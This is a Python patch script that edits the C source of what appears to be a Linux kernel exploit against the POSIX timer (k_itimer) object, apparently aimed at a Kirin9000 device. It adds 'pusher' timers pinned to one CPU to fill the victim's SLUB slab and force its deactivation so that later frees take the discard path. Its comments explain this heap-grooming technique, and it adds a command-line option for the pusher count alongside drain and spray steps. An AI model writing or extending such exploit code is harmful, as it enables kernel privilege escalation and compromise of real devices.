p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# --- pushers: fill the victim's slab right after the victim exists ----------
s = s.replace('''static void churn_timers(int n)''',
'''/* ------------------------------------------------------------------------
 * Pushers: 29 timers allocated *after* the victim, from the same CPU.
 *
 * SLUB only discards an empty slab through __slab_free()'s
 * "!new.inuse && nr_partial >= min_partial" branch.  A slab that becomes empty
 * while it is still the CPU's *active* slab never takes that branch: it is
 * deactivated and parked (frozen) on c->partial instead, where nothing will
 * evaluate it again (cpu_partial for this size class is 13 objects).
 *
 * Allocating 29 objects after the victim fills the victim's slab and forces
 * ___slab_alloc() -> deactivate_slab() on it, moving the active slab elsewhere.
 * From then on every free that empties it goes through the discard path.
 * ---------------------------------------------------------------------- */
static timer_t g_push[64];
static int g_push_n;

static void *push_thread(void *arg)
{
    struct sigevent ev;
    int n = (int)(long)arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_push[i]) != 0)
            break;
    g_push_n = i;
    return NULL;
}

static int push_timers(int n)
{
    pthread_t th;
    if (n > 64)
        n = 64;
    g_push_n = 0;
    if (pthread_create(&th, NULL, push_thread, (void *)(long)n) != 0)
        return 0;
    pthread_join(th, NULL);
    return g_push_n;
}

static void free_pushers(void)
{
    for (int i = 0; i < g_push_n; i++)
        timer_delete(g_push[i]);
    g_push_n = 0;
}

static void churn_timers(int n)''')

# --- sequence: after 'T', push; then drain both; then spray ---------------
s = s.replace('''        if (idx == 0)
            logf_("round%d: %d VMAs fragmented, etid=%d, helpers up\\n", idx, nvma,
                  g_etid);
    }''',
'''        if (idx == 0)
            logf_("round%d: %d VMAs fragmented, etid=%d, helpers up\\n", idx, nvma,
                  g_etid);
        /* the victim k_itimer is armed: fill its slab and push the active slab
         * away from it (see push_thread) */
        if (cfg->pushers)
            logf_("round%d: %d pushers\\n", idx, push_timers(cfg->pushers));
    }''')

s = s.replace('''    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");''',
              '''    free_prefill();
    free_pushers();
    if (g_verbose)
        dump_slab("after-drain");''')

s = s.replace('''    int skb_only;      /* skip the (ineffective) anon-page spray */''',
              '''    int skb_only;      /* skip the (ineffective) anon-page spray */
    int pushers;       /* timers allocated after the victim to fill its slab */''')
s = s.replace('''    cfg.skb_only = 0;''', '''    cfg.skb_only = 0;
    cfg.pushers = 29;''')
s = s.replace('''        else if (!strcmp(argv[i], "--poison"))''',
              '''        else if (!strcmp(argv[i], "--pushers") && i + 1 < argc)
            cfg.pushers = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--poison"))''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
